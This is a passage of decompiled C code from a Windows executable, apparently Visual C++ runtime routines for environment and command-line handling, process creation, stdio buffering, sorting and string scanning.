        uVar15 = (longlong)pcVar14 - (longlong)pcVar7;
        pbVar6 = (byte *)*param_1;
        plVar10 = param_1;
        local_68 = pcVar7;
        while (pbVar6 != (byte *)0x0) {
          uVar13 = 0xffffffffffffffff;
          do {
            uVar12 = uVar13 + 1;
            lVar16 = uVar13 + 1;
            uVar13 = uVar12;
          } while (local_58[lVar16] != 0);
          uVar13 = FUN_14001c020(pbVar6,local_58,uVar12);
          if ((int)uVar13 == 0) {
            bVar1 = true;
            break;
          }
          plVar10 = plVar10 + 1;
          pbVar6 = (byte *)*plVar10;
        }
        uVar13 = lVar11 + uVar15 + lVar17;
        if (bVar1) {
          uVar13 = lVar11 + uVar15;
        }
        pcVar7 = _calloc_base(uVar13,1);
        if (pcVar7 != (char *)0x0) {
          pcVar14 = pcVar7;
          if (uVar15 != 0) {
            FUN_14001d9c0((undefined8 *)pcVar7,(undefined8 *)local_68,uVar15);
            uVar13 = uVar13 - uVar15;
            pcVar14 = pcVar7 + uVar15;
          }
          for (; *param_1 != 0; param_1 = param_1 + 1) {
            uVar8 = FUN_14000eab0(pcVar14,uVar13,*param_1);
            if ((int)uVar8 != 0) goto LAB_140019a37;
            lVar16 = -1;
            do {
              lVar11 = lVar16;
              lVar16 = lVar11 + 1;
            } while (*(char *)(*param_1 + lVar16) != '\0');
            lVar11 = lVar11 + 2;
            pcVar14 = pcVar14 + lVar11;
            uVar13 = uVar13 - lVar11;
          }
          if (!bVar1) {
            uVar8 = FUN_14000eab0(pcVar14,lVar17,(longlong)local_58);
            if ((((int)uVar8 != 0) ||
                (uVar8 = FUN_1400196d0(pcVar14,lVar17,0x140025c80), (int)uVar8 != 0)) ||
               ((local_70 != (LPVOID)0x0 &&
                (uVar8 = FUN_1400196d0(pcVar14,lVar17,(longlong)local_70), (int)uVar8 != 0))))
            goto LAB_140019a37;
            pcVar14 = pcVar14 + lVar17;
          }
          if (pcVar14 == pcVar7) {
            *pcVar14 = '\0';
            pcVar14 = pcVar14 + 1;
          }
          *pcVar14 = '\0';
          *local_60 = pcVar7;
          FUN_14000f150((LPVOID)0x0);
          FUN_14000f150(pcVar5);
          FUN_14000f150(local_70);
          goto LAB_140019a0e;
        }
        FUN_14000f030(0xe);
        p_Var3 = FUN_14000f0a0();
        *(undefined4 *)p_Var3 = 0xc;
        FUN_14000f150((LPVOID)0x0);
        FUN_14000f150(pcVar5);
        uVar9 = 0xc;
      }
    }
    else {
      if (iVar2 == 0x16) {
LAB_140019a37:
                    /* WARNING: Subroutine does not return */
        _invoke_watson((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0);
      }
      p_Var3 = FUN_14000f0a0();
      uVar9 = *(undefined4 *)p_Var3;
    }
    FUN_14000f150(local_70);
  }
  return uVar9;
}


// Function: FUN_140019a4c

undefined4
FUN_140019a4c(longlong *param_1,longlong *param_2,undefined8 *param_3,undefined8 *param_4)

{
  int iVar1;
  longlong lVar2;
  char *pcVar4;
  __acrt_ptd *p_Var5;
  undefined8 uVar6;
  longlong lVar7;
  longlong *plVar8;
  char *pcVar9;
  undefined4 uVar10;
  char *pcVar11;
  char *pcVar12;
  LPVOID local_res8;
  longlong lVar3;
  
  uVar10 = 0xffffffff;
  plVar8 = param_1;
  pcVar4 = (char *)0x0;
  while (*plVar8 != 0) {
    lVar7 = *plVar8;
    plVar8 = plVar8 + 1;
    lVar2 = -1;
    do {
      lVar3 = lVar2;
      lVar2 = lVar3 + 1;
    } while (*(char *)(lVar7 + lVar2) != '\0');
    pcVar4 = pcVar4 + lVar3 + 2;
  }
  pcVar9 = (char *)0x1;
  if ((char *)0x1 < pcVar4) {
    pcVar9 = pcVar4;
  }
  pcVar4 = _calloc_base((ulonglong)pcVar9,1);
  if (pcVar4 == (char *)0x0) {
    FUN_14000f030(8);
    p_Var5 = FUN_14000f0a0();
    iVar1 = 0xc;
    *(undefined4 *)p_Var5 = 0xc;
    pcVar4 = (char *)0x0;
  }
  else {
    lVar7 = *param_1;
    pcVar12 = pcVar4;
    if (lVar7 == 0) {
      iVar1 = 0;
    }
    else {
      do {
        uVar6 = FUN_14000eab0(pcVar12,(longlong)(pcVar9 + ((longlong)pcVar4 - (longlong)pcVar12)),
                              lVar7);
        if ((int)uVar6 != 0) {
                    /* WARNING: Subroutine does not return */
          _invoke_watson((wchar_t *)0x0,(wchar_t *)0x0,(wchar_t *)0x0,0,0);
        }
        lVar7 = -1;
        do {
          lVar7 = lVar7 + 1;
        } while (*(char *)(*param_1 + lVar7) != '\0');
        pcVar11 = pcVar12 + lVar7;
        param_1 = param_1 + 1;
        *pcVar11 = ' ';
        pcVar12 = pcVar11 + 1;
        lVar7 = *param_1;
      } while (lVar7 != 0);
      *pcVar11 = '\0';
      iVar1 = 0;
    }
  }
  FUN_14000f150((LPVOID)0x0);
  if (iVar1 == 0) {
    local_res8 = (LPVOID)0x0;
    iVar1 = FUN_14001975c(param_2,&local_res8);
    if (iVar1 == 0) {
      *param_3 = pcVar4;
      *param_4 = local_res8;
      FUN_14000f150((LPVOID)0x0);
      uVar10 = 0;
      pcVar4 = (char *)0x0;
    }
    else {
      FUN_14000f150(local_res8);
    }
  }
  FUN_14000f150(pcVar4);
  return uVar10;
}


// Function: FUN_140019bb0

LPCWSTR FUN_140019bb0(char *param_1,char *param_2,LPSECURITY_ATTRIBUTES param_3,
                     LPSECURITY_ATTRIBUTES param_4,BOOL param_5,DWORD param_6,LPVOID param_7,
                     char *param_8,LPSTARTUPINFOW param_9,LPPROCESS_INFORMATION param_10)

{
  uint uVar1;
  INT_PTR IVar2;
  LPCWSTR lpCurrentDirectory;
  LPCWSTR pWVar3;
  uint uVar4;
  undefined1 local_e8 [8];
  longlong local_e0;
  longlong local_d8;
  char local_c8;
  undefined8 local_c0;
  undefined8 local_b8;
  LPCWSTR local_b0;
  undefined8 local_a8;
  undefined8 local_a0;
  char local_98;
  undefined8 local_90;
  undefined8 local_88;
  LPWSTR local_80;
  undefined8 local_78;
  undefined8 local_70;
  char local_68;
  undefined8 local_60;
  undefined8 local_58;
  LPCWSTR local_50;
  undefined8 local_48;
  undefined8 local_40;
  char local_38;
  
  pWVar3 = (LPCWSTR)0x0;
  local_60 = 0;
  local_58 = 0;
  local_50 = (LPCWSTR)0x0;
  local_48 = 0;
  uVar4 = 0;
  local_40 = 0;
  local_38 = '\0';
  local_90 = 0;
  local_88 = 0;
  local_80 = (LPWSTR)0x0;
  local_78 = 0;
  local_70 = 0;
  local_68 = '\0';
  local_c0 = 0;
  local_b8 = 0;
  local_b0 = (LPCWSTR)0x0;
  local_a8 = 0;
  local_a0 = 0;
  local_98 = '\0';
  _LocaleUpdate::_LocaleUpdate((_LocaleUpdate *)&local_e0,(__crt_locale_pointers *)0x0);
  uVar1 = 0xfde9;
  if (*(int *)(local_d8 + 0xc) == 0xfde9) {
    if (local_c8 != '\0') {
      *(uint *)(local_e0 + 0x3a8) = *(uint *)(local_e0 + 0x3a8) & 0xfffffffd;
    }
  }
  else {
    IVar2 = FUN_14000f3f0();
    if ((int)IVar2 == 0) {
      if (local_c8 != '\0') {
        *(uint *)(local_e0 + 0x3a8) = *(uint *)(local_e0 + 0x3a8) & 0xfffffffd;
      }
      uVar1 = 1;
    }
    else {
      uVar1 = uVar4;
      if (local_c8 != '\0') {
        *(uint *)(local_e0 + 0x3a8) = *(uint *)(local_e0 + 0x3a8) & 0xfffffffd;
      }
    }
  }
  uVar1 = FUN_1400134a8(param_1,(longlong)&local_60,local_e8,uVar1);
  lpCurrentDirectory = pWVar3;
  if (uVar1 == 0) {
    _LocaleUpdate::_LocaleUpdate((_LocaleUpdate *)&local_e0,(__crt_locale_pointers *)0x0);
    uVar1 = 0xfde9;
    if (*(int *)(local_d8 + 0xc) == 0xfde9) {
      if (local_c8 != '\0') {
        *(uint *)(local_e0 + 0x3a8) = *(uint *)(local_e0 + 0x3a8) & 0xfffffffd;
      }
    }
    else {
      IVar2 = FUN_14000f3f0();
      if ((int)IVar2 == 0) {
        if (local_c8 != '\0') {
          *(uint *)(local_e0 + 0x3a8) = *(uint *)(local_e0 + 0x3a8) & 0xfffffffd;
        }
        uVar1 = 1;
      }
      else {
        uVar1 = uVar4;
        if (local_c8 != '\0') {
          *(uint *)(local_e0 + 0x3a8) = *(uint *)(local_e0 + 0x3a8) & 0xfffffffd;
        }
      }
    }
    uVar1 = FUN_1400134a8(param_2,(longlong)&local_90,local_e8,uVar1);
    lpCurrentDirectory = (LPCWSTR)0x0;
    if (uVar1 == 0) {
      lpCurrentDirectory = pWVar3;
      if (param_8 != (char *)0x0) {
        _LocaleUpdate::_LocaleUpdate((_LocaleUpdate *)&local_e0,(__crt_locale_pointers *)0x0);
        if (*(int *)(local_d8 + 0xc) == 0xfde9) {
          uVar4 = 0xfde9;
          if (local_c8 != '\0') {
            *(uint *)(local_e0 + 0x3a8) = *(uint *)(local_e0 + 0x3a8) & 0xfffffffd;
          }
        }
        else {
          IVar2 = FUN_14000f3f0();
          if ((int)IVar2 == 0) {
            if (local_c8 != '\0') {
              *(uint *)(local_e0 + 0x3a8) = *(uint *)(local_e0 + 0x3a8) & 0xfffffffd;
            }
            uVar4 = 1;
          }
          else if (local_c8 != '\0') {
            *(uint *)(local_e0 + 0x3a8) = *(uint *)(local_e0 + 0x3a8) & 0xfffffffd;
          }
        }
        uVar1 = FUN_1400134a8(param_8,(longlong)&local_c0,local_e8,uVar4);
        lpCurrentDirectory = local_b0;
        if (uVar1 != 0) goto LAB_140019e18;
      }
      uVar1 = CreateProcessW(local_50,local_80,param_3,param_4,param_5,param_6,param_7,
                             lpCurrentDirectory,param_9,param_10);
      pWVar3 = (LPCWSTR)(ulonglong)uVar1;
    }
  }
LAB_140019e18:
  if (local_98 != '\0') {
    FUN_14000f150(lpCurrentDirectory);
  }
  if (local_68 != '\0') {
    FUN_14000f150(local_80);
  }
  if (local_38 != '\0') {
    FUN_14000f150(local_50);
  }
  return pWVar3;
}


// Function: FUN_140019e68

char * FUN_140019e68(char *param_1,char *param_2,ulonglong param_3)

{
  char cVar1;
  __acrt_ptd *p_Var2;
  char *pcVar3;
  char *pcVar4;
  char *pcVar5;
  
  if (param_2 != (char *)0x0) {
    if (param_3 != 0) {
      *param_2 = '\0';
    }
    if (1 < param_3) {
      for (; cVar1 = *param_1, cVar1 == ';'; param_1 = param_1 + 1) {
      }
      pcVar5 = param_2 + (param_3 - 1);
      pcVar4 = param_1;
      while (cVar1 != '\0') {
        if (cVar1 == ';') goto LAB_140019f0e;
        pcVar3 = pcVar4 + 1;
        if (cVar1 == '\"') {
          cVar1 = *pcVar3;
          while ((cVar1 != '\0' && (cVar1 != '\"'))) {
            *param_2 = cVar1;
            pcVar3 = pcVar3 + 1;
            param_2 = param_2 + 1;
            if (param_2 == pcVar5) goto LAB_140019eff;
            cVar1 = *pcVar3;
          }
          pcVar4 = pcVar3 + 1;
          if (cVar1 == '\0') {
            pcVar4 = pcVar3;
          }
        }
        else {
          *param_2 = cVar1;
          param_2 = param_2 + 1;
          pcVar4 = pcVar3;
          if (param_2 == pcVar5) {
LAB_140019eff:
            *param_2 = '\0';
            p_Var2 = FUN_14000f0a0();
            *(undefined4 *)p_Var2 = 0x22;
            return (char *)0x0;
          }
        }
        cVar1 = *pcVar4;
      }
      goto LAB_140019f16;
    }
  }
  p_Var2 = FUN_14000f0a0();
  *(undefined4 *)p_Var2 = 0x16;
  return (char *)0x0;
LAB_140019f0e:
  do {
    pcVar4 = pcVar4 + 1;
  } while (*pcVar4 == ';');
LAB_140019f16:
  *param_2 = '\0';
  if (pcVar4 == param_1) {
    pcVar4 = (char *)0x0;
  }
  return pcVar4;
}


// Function: FUN_140019f2c

ulonglong FUN_140019f2c(FILE *param_1)

{
  uint *puVar1;
  byte bVar2;
  byte *pbVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  __acrt_ptd *p_Var7;
  undefined *puVar8;
  
  if (param_1 == (FILE *)0x0) {
    p_Var7 = FUN_14000f0a0();
    *(undefined4 *)p_Var7 = 0x16;
    FUN_14000eef8();
  }
  else if (((*(uint *)((longlong)&param_1->_base + 4) >> 0xd & 1) != 0) &&
          ((*(uint *)((longlong)&param_1->_base + 4) >> 0xc & 1) == 0)) {
    if ((*(uint *)((longlong)&param_1->_base + 4) >> 1 & 1) == 0) {
      LOCK();
      puVar1 = (uint *)((longlong)&param_1->_base + 4);
      *puVar1 = *puVar1 | 1;
      UNLOCK();
      if (((ulonglong)param_1->_base & 0x4c000000000) == 0) {
        __acrt_stdio_allocate_buffer_nolock(&param_1->_ptr);
      }
      pbVar3 = *(byte **)&param_1->_cnt;
      uVar6 = param_1->_charbuf;
      param_1->_ptr = (char *)pbVar3;
      uVar4 = _fileno(param_1);
      iVar5 = FUN_140017540(uVar4,pbVar3,uVar6);
      *(int *)&param_1->_base = iVar5;
      if (1 < iVar5 + 1U) {
        if (((ulonglong)param_1->_base & 0x600000000) == 0) {
          iVar5 = _fileno(param_1);
          if ((iVar5 == -1) || (iVar5 = _fileno(param_1), iVar5 == -2)) {
            puVar8 = &DAT_14004b1f0;
          }
          else {
            iVar5 = _fileno(param_1);
            uVar6 = _fileno(param_1);
            puVar8 = (undefined *)
                     ((&DAT_14004c520)[(longlong)iVar5 >> 6] + (ulonglong)(uVar6 & 0x3f) * 0x48);
          }
          if ((puVar8[0x38] & 0x82) == 0x82) {
            LOCK();
            puVar1 = (uint *)((longlong)&param_1->_base + 4);
            *puVar1 = *puVar1 | 0x20;
            UNLOCK();
          }
        }
        if (((param_1->_charbuf == 0x200) &&
            ((*(uint *)((longlong)&param_1->_base + 4) >> 6 & 1) != 0)) &&
           ((*(uint *)((longlong)&param_1->_base + 4) >> 8 & 1) == 0)) {
          param_1->_charbuf = 0x1000;
        }
        *(int *)&param_1->_base = *(int *)&param_1->_base + -1;
        bVar2 = *param_1->_ptr;
        param_1->_ptr = param_1->_ptr + 1;
        return (ulonglong)bVar2;
      }
      LOCK();
      puVar1 = (uint *)((longlong)&param_1->_base + 4);
      *puVar1 = *puVar1 | (-(uint)(iVar5 != 0) & 8) + 8;
      UNLOCK();
      *(undefined4 *)&param_1->_base = 0;
    }
    else {
      LOCK();
      puVar1 = (uint *)((longlong)&param_1->_base + 4);
      *puVar1 = *puVar1 | 0x10;
      UNLOCK();
    }
  }
  return 0xffffffff;
}


// Function: __acrt_stdio_allocate_buffer_nolock

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */
/* Library Function - Single Match
    __acrt_stdio_allocate_buffer_nolock
   
   Library: Visual Studio 2019 Release */

void __acrt_stdio_allocate_buffer_nolock(undefined8 *param_1)

{
  LPVOID pvVar1;
  undefined4 uVar2;
  
  _DAT_14004c288 = _DAT_14004c288 + 1;
  uVar2 = 0x1000;
  pvVar1 = _calloc_base(0x1000,1);
  param_1[1] = pvVar1;
  FUN_14000f150((LPVOID)0x0);
  if (param_1[1] == 0) {
    LOCK();
    *(uint *)((longlong)param_1 + 0x14) = *(uint *)((longlong)param_1 + 0x14) | 0x400;
    UNLOCK();
    uVar2 = 2;
    param_1[1] = (longlong)param_1 + 0x1c;
  }
  else {
    LOCK();
    *(uint *)((longlong)param_1 + 0x14) = *(uint *)((longlong)param_1 + 0x14) | 0x40;
    UNLOCK();
  }
  *(undefined4 *)(param_1 + 4) = uVar2;
  *(undefined4 *)(param_1 + 2) = 0;
  *param_1 = param_1[1];
  return;
}


// Function: FUN_14001a110

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

void FUN_14001a110(undefined1 *param_1,ulonglong param_2,ulonglong param_3,undefined *param_4)

{
  undefined1 uVar1;
  int iVar2;
  __acrt_ptd *p_Var3;
  undefined1 *puVar4;
  longlong lVar5;
  undefined1 *puVar6;
  undefined1 *puVar7;
  undefined1 *puVar8;
  ulonglong uVar9;
  undefined1 *puVar10;
  undefined1 auStack_468 [32];
  longlong local_448;
  undefined8 local_438 [62];
  undefined8 local_248 [62];
  ulonglong local_58;
  
  local_58 = DAT_14004b040 ^ (ulonglong)auStack_468;
  if ((((param_1 == (undefined1 *)0x0) && (param_2 != 0)) || (param_3 == 0)) ||
     (param_4 == (undefined *)0x0)) {
    p_Var3 = FUN_14000f0a0();
    *(undefined4 *)p_Var3 = 0x16;
    FUN_14000eef8();
  }
  else {
    FUN_14001c628();
    FUN_14001d600((undefined1 (*) [32])local_438,0,0x1f0);
    FUN_14001d600((undefined1 (*) [32])local_248,0,0x1f0);
    if (1 < param_2) {
      local_448 = 0;
      puVar10 = param_1 + (param_2 - 1) * param_3;
LAB_14001a1d0:
      while (uVar9 = (ulonglong)((longlong)puVar10 - (longlong)param_1) / param_3 + 1, 8 < uVar9) {
        lVar5 = (uVar9 >> 1) * param_3;
        puVar7 = param_1 + lVar5;
        iVar2 = (*(code *)param_4)(param_1,puVar7);
        if ((0 < iVar2) && (puVar6 = puVar7, uVar9 = param_3, param_1 != puVar7)) {
          do {
            uVar1 = puVar6[-lVar5];
            puVar6[-lVar5] = *puVar6;
            *puVar6 = uVar1;
            uVar9 = uVar9 - 1;
            puVar6 = puVar6 + 1;
          } while (uVar9 != 0);
        }
        iVar2 = (*(code *)param_4)(param_1,puVar10);
        if ((0 < iVar2) && (param_1 != puVar10)) {
          puVar6 = puVar10;
          uVar9 = param_3;
          do {
            uVar1 = puVar6[(longlong)param_1 - (longlong)puVar10];
            puVar6[(longlong)param_1 - (longlong)puVar10] = *puVar6;
            *puVar6 = uVar1;
            puVar6 = puVar6 + 1;
            uVar9 = uVar9 - 1;
          } while (uVar9 != 0);
        }
        iVar2 = (*(code *)param_4)(puVar7);
        puVar6 = param_1;
        puVar8 = puVar10;
        if ((0 < iVar2) && (puVar7 != puVar10)) {
          puVar4 = puVar10;
          uVar9 = param_3;
          do {
            uVar1 = puVar4[(longlong)puVar7 - (longlong)puVar10];
            puVar4[(longlong)puVar7 - (longlong)puVar10] = *puVar4;
            *puVar4 = uVar1;
            puVar4 = puVar4 + 1;
            uVar9 = uVar9 - 1;
          } while (uVar9 != 0);
        }
LAB_14001a340:
        puVar4 = puVar7;
        if (puVar6 < puVar4) {
          do {
            puVar6 = puVar6 + param_3;
            if (puVar4 <= puVar6) goto LAB_14001a360;
            iVar2 = (*(code *)param_4)(puVar6);
          } while (iVar2 < 1);
        }
        else {
LAB_14001a360:
          do {
            puVar6 = puVar6 + param_3;
            if (puVar10 < puVar6) break;
            iVar2 = (*(code *)param_4)(puVar6);
          } while (iVar2 < 1);
        }
        do {
          puVar7 = puVar8;
          puVar8 = puVar7 + -param_3;
          if (puVar8 <= puVar4) break;
          iVar2 = (*(code *)param_4)(puVar8);
        } while (0 < iVar2);
        if (puVar6 <= puVar8) {
          if (puVar8 != puVar6) {
            puVar7 = puVar8;
            uVar9 = param_3;
            do {
              uVar1 = puVar7[(longlong)puVar6 - (longlong)puVar8];
              puVar7[(longlong)puVar6 - (longlong)puVar8] = *puVar7;
              *puVar7 = uVar1;
              puVar7 = puVar7 + 1;
              uVar9 = uVar9 - 1;
            } while (uVar9 != 0);
          }
          puVar7 = puVar6;
          if (puVar4 != puVar8) {
            puVar7 = puVar4;
          }
          goto LAB_14001a340;
        }
        if (puVar4 < puVar7) {
          do {
            puVar7 = puVar7 + -param_3;
            if (puVar7 <= puVar4) goto LAB_14001a3e7;
            iVar2 = (*(code *)param_4)(puVar7);
          } while (iVar2 == 0);
        }
        else {
LAB_14001a3e7:
          do {
            puVar7 = puVar7 + -param_3;
            if (puVar7 <= param_1) break;
            iVar2 = (*(code *)param_4)(puVar7);
          } while (iVar2 == 0);
        }
        if ((longlong)puVar7 - (longlong)param_1 < (longlong)puVar10 - (longlong)puVar6)
        goto LAB_14001a43d;
        if (param_1 < puVar7) {
          local_438[local_448] = param_1;
          local_248[local_448] = puVar7;
          local_448 = local_448 + 1;
        }
        param_1 = puVar6;
        if (puVar10 <= puVar6) goto LAB_14001a253;
      }
      for (; puVar6 = param_1, puVar7 = param_1, param_1 < puVar10; puVar10 = puVar10 + -param_3) {
        while (puVar8 = puVar6, puVar7 = puVar7 + param_3, puVar7 <= puVar10) {
          iVar2 = (*(code *)param_4)(puVar7,puVar8);
          puVar6 = puVar7;
          if (iVar2 < 1) {
            puVar6 = puVar8;
          }
        }
        if (puVar8 != puVar10) {
          puVar7 = puVar10;
          uVar9 = param_3;
          do {
            uVar1 = puVar7[(longlong)puVar8 - (longlong)puVar10];
            puVar7[(longlong)puVar8 - (longlong)puVar10] = *puVar7;
            *puVar7 = uVar1;
            puVar7 = puVar7 + 1;
            uVar9 = uVar9 - 1;
          } while (uVar9 != 0);
        }
      }
      goto LAB_14001a253;
    }
  }
  return;
LAB_14001a43d:
  if (puVar6 < puVar10) {
    local_438[local_448] = puVar6;
    local_248[local_448] = puVar10;
    local_448 = local_448 + 1;
  }
  puVar10 = puVar7;
  if (puVar7 <= param_1) {
LAB_14001a253:
    local_448 = local_448 + -1;
    if (local_448 < 0) {
      return;
    }
    param_1 = (undefined1 *)local_438[local_448];
    puVar10 = (undefined1 *)local_248[local_448];
  }
  goto LAB_14001a1d0;
}


// Function: FUN_14001a4b0

undefined4 FUN_14001a4b0(char *param_1,longlong param_2,longlong param_3,longlong param_4)

{
  char cVar1;
  __acrt_ptd *p_Var2;
  longlong lVar3;
  char *pcVar4;
  longlong lVar5;
  longlong lVar6;
  
  if (param_4 == 0) {
    if (param_1 == (char *)0x0) {
      if (param_2 == 0) {
        return 0;
      }
      goto LAB_14001a509;
    }
  }
  else if (param_1 == (char *)0x0) goto LAB_14001a509;
  if (param_2 != 0) {
    if (param_4 == 0) {
      *param_1 = '\0';
      return 0;
    }
    if (param_3 != 0) {
      pcVar4 = param_1;
      lVar5 = param_2;
      lVar3 = param_4;
      if (param_4 == -1) {
        do {
          cVar1 = pcVar4[param_3 - (longlong)param_1];
          *pcVar4 = cVar1;
          if (cVar1 == '\0') {
            return 0;
          }
          lVar5 = lVar5 + -1;
          pcVar4 = pcVar4 + 1;
        } while (lVar5 != 0);
        lVar5 = 0;
      }
      else {
        do {
          lVar6 = lVar3;
          cVar1 = pcVar4[param_3 - (longlong)param_1];
          *pcVar4 = cVar1;
          pcVar4 = pcVar4 + 1;
          if (cVar1 == '\0') {
            return 0;
          }
          lVar5 = lVar5 + -1;
        } while ((lVar5 != 0) && (lVar3 = lVar6 + -1, lVar6 + -1 != 0));
        lVar3 = lVar6 + -1;
        if (lVar5 == 0) {
          lVar3 = lVar6;
        }
        if (lVar3 == 0) {
          *pcVar4 = '\0';
        }
      }
      if (lVar5 != 0) {
        return 0;
      }
      if (param_4 == -1) {
        param_1[param_2 + -1] = '\0';
        return 0x50;
      }
      *param_1 = '\0';
      p_Var2 = FUN_14000f0a0();
      *(undefined4 *)p_Var2 = 0x22;
      FUN_14000eef8();
      return 0x22;
    }
    *param_1 = '\0';
  }
LAB_14001a509:
  p_Var2 = FUN_14000f0a0();
  *(undefined4 *)p_Var2 = 0x16;
  FUN_14000eef8();
  return 0x16;
}


// Function: FUN_14001a5e0

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

byte * FUN_14001a5e0(byte *param_1,byte *param_2)

{
  byte *pbVar1;
  byte bVar2;
  byte local_38 [56];
  
  bVar2 = *param_2;
  local_38[0] = 0;
  local_38[1] = 0;
  local_38[2] = 0;
  local_38[3] = 0;
  local_38[4] = 0;
  local_38[5] = 0;
  local_38[6] = 0;
  local_38[7] = 0;
  local_38[8] = 0;
  local_38[9] = 0;
  local_38[10] = 0;
  local_38[0xb] = 0;
  local_38[0xc] = 0;
  local_38[0xd] = 0;
  local_38[0xe] = 0;
  local_38[0xf] = 0;
  local_38[0x10] = 0;
  local_38[0x11] = 0;
  local_38[0x12] = 0;
  local_38[0x13] = 0;
  local_38[0x14] = 0;
  local_38[0x15] = 0;
  local_38[0x16] = 0;
  local_38[0x17] = 0;
  local_38[0x18] = 0;
  local_38[0x19] = 0;
  local_38[0x1a] = 0;
  local_38[0x1b] = 0;
  local_38[0x1c] = 0;
  local_38[0x1d] = 0;
  local_38[0x1e] = 0;
  local_38[0x1f] = 0;
  while (bVar2 != 0) {
    local_38[(longlong)(int)(uint)bVar2 >> 3] =
         local_38[(longlong)(int)(uint)bVar2 >> 3] | '\x01' << (bVar2 & 7);
    pbVar1 = param_2 + 1;
    param_2 = param_2 + 1;
    bVar2 = *pbVar1;
  }
  bVar2 = *param_1;
  while( true ) {
    if (bVar2 == 0) {
      return (byte *)0x0;
    }
    if ((local_38[bVar2 >> 3] >> (bVar2 & 7) & 1) != 0) break;
    bVar2 = param_1[1];
    param_1 = param_1 + 1;
  }
  return param_1;
}


// Function: FUN_14001a680

/* WARNING: Removing unreachable block (ram,0x00014001a91c) */
/* WARNING: Removing unreachable block (ram,0x00014001a915) */
/* WARNING: Removing unreachable block (ram,0x00014001a90e) */
/* WARNING: Removing unreachable block (ram,0x00014001a907) */
/* WARNING: Removing unreachable block (ram,0x00014001a900) */
/* WARNING: Removing unreachable block (ram,0x00014001a8f9) */
/* WARNING: Removing unreachable block (ram,0x00014001a8f2) */
/* WARNING: Removing unreachable block (ram,0x00014001a8eb) */
/* WARNING: Removing unreachable block (ram,0x00014001a8e4) */
/* WARNING: Removing unreachable block (ram,0x00014001a8dd) */
/* WARNING: Removing unreachable block (ram,0x00014001a8d6) */
/* WARNING: Removing unreachable block (ram,0x00014001a8cf) */
/* WARNING: Removing unreachable block (ram,0x00014001a8c8) */
/* WARNING: Removing unreachable block (ram,0x00014001a8c1) */
/* WARNING: Removing unreachable block (ram,0x00014001a8ba) */
/* WARNING: Removing unreachable block (ram,0x00014001a77d) */
/* WARNING: Removing unreachable block (ram,0x00014001a78c) */
/* WARNING: Removing unreachable block (ram,0x00014001a79b) */
/* WARNING: Removing unreachable block (ram,0x00014001a7aa) */
/* WARNING: Removing unreachable block (ram,0x00014001a7b9) */
/* WARNING: Removing unreachable block (ram,0x00014001a7c5) */
/* WARNING: Removing unreachable block (ram,0x00014001a7d1) */
/* WARNING: Removing unreachable block (ram,0x00014001a7dd) */
/* WARNING: Removing unreachable block (ram,0x00014001a7e9) */
/* WARNING: Removing unreachable block (ram,0x00014001a7f5) */
/* WARNING: Removing unreachable block (ram,0x00014001a801) */
/* WARNING: Removing unreachable block (ram,0x00014001a80d) */
/* WARNING: Removing unreachable block (ram,0x00014001a819) */
/* WARNING: Removing unreachable block (ram,0x00014001a825) */
/* WARNING: Removing unreachable block (ram,0x00014001a831) */

byte * FUN_14001a680(byte *param_1,byte *param_2)

{
  byte bVar1;
  uint uVar2;
  ushort uVar3;
  undefined1 auVar4 [16];
  undefined1 auVar5 [16];
  undefined1 auVar6 [16];
  undefined1 auVar7 [16];
  undefined1 auVar8 [16];
  undefined1 auVar9 [16];
  undefined1 auVar10 [16];
  undefined1 auVar11 [16];
  undefined1 auVar12 [16];
  undefined1 auVar13 [16];
  undefined1 auVar14 [16];
  undefined1 auVar15 [16];
  undefined1 auVar16 [16];
  undefined1 auVar17 [16];
  undefined1 auVar18 [16];
  byte *pbVar19;
  undefined1 (*pauVar20) [16];
  ulonglong uVar21;
  undefined1 auVar22 [16];
  undefined1 auVar23 [16];
  undefined1 auVar24 [16];
  undefined1 auVar26 [16];
  undefined1 auVar27 [16];
  undefined1 auVar28 [16];
  undefined1 auVar29 [16];
  undefined1 auVar30 [16];
  undefined1 auVar31 [16];
  undefined1 auVar32 [16];
  undefined1 auVar33 [16];
  undefined1 auVar34 [16];
  longlong lVar25;
  
  uVar21 = (ulonglong)((uint)param_2 & 0xf);
  pauVar20 = (undefined1 (*) [16])(param_2 + -uVar21);
  auVar33 = *pauVar20;
  switch(uVar21) {
  case 1:
    auVar33 = auVar33 >> 8;
    break;
  case 2:
    auVar33 = auVar33 >> 0x10;
    break;
  case 3:
    auVar33 = auVar33 >> 0x18;
    break;
  case 4:
    auVar33 = auVar33 >> 0x20;
    break;
  case 5:
    auVar33 = auVar33 >> 0x28;
    break;
  case 6:
    auVar33 = auVar33 >> 0x30;
    break;
  case 7:
    auVar33 = auVar33 >> 0x38;
    break;
  case 8:
    auVar33 = auVar33 >> 0x40;
    break;
  case 9:
    auVar33 = auVar33 >> 0x48;
    break;
  case 10:
    auVar33 = auVar33 >> 0x50;
    break;
  case 0xb:
    auVar33 = auVar33 >> 0x58;
    break;
  case 0xc:
    auVar33 = auVar33 >> 0x60;
    break;
  case 0xd:
    auVar33 = auVar33 >> 0x68;
    break;
  case 0xe:
    auVar33 = auVar33 >> 0x70;
    break;
  case 0xf:
    auVar33 = auVar33 >> 0x78;
  }
  auVar22[0] = -(auVar33[0] == '\0');
  auVar22[1] = -(auVar33[1] == '\0');
  auVar22[2] = -(auVar33[2] == '\0');
  auVar22[3] = -(auVar33[3] == '\0');
  auVar22[4] = -(auVar33[4] == '\0');
  auVar22[5] = -(auVar33[5] == '\0');
  auVar22[6] = -(auVar33[6] == '\0');
  auVar22[7] = -(auVar33[7] == '\0');
  auVar22[8] = -(auVar33[8] == '\0');
  auVar22[9] = -(auVar33[9] == '\0');
  auVar22[10] = -(auVar33[10] == '\0');
  auVar22[0xb] = -(auVar33[0xb] == '\0');
  auVar22[0xc] = -(auVar33[0xc] == '\0');
  auVar22[0xd] = -(auVar33[0xd] == '\0');
  auVar22[0xe] = -(auVar33[0xe] == '\0');
  auVar22[0xf] = -(auVar33[0xf] == '\0');
  uVar3 = (ushort)(SUB161(auVar22 >> 7,0) & 1) | (ushort)(SUB161(auVar22 >> 0xf,0) & 1) << 1 |
          (ushort)(SUB161(auVar22 >> 0x17,0) & 1) << 2 |
          (ushort)(SUB161(auVar22 >> 0x1f,0) & 1) << 3 |
          (ushort)(SUB161(auVar22 >> 0x27,0) & 1) << 4 |
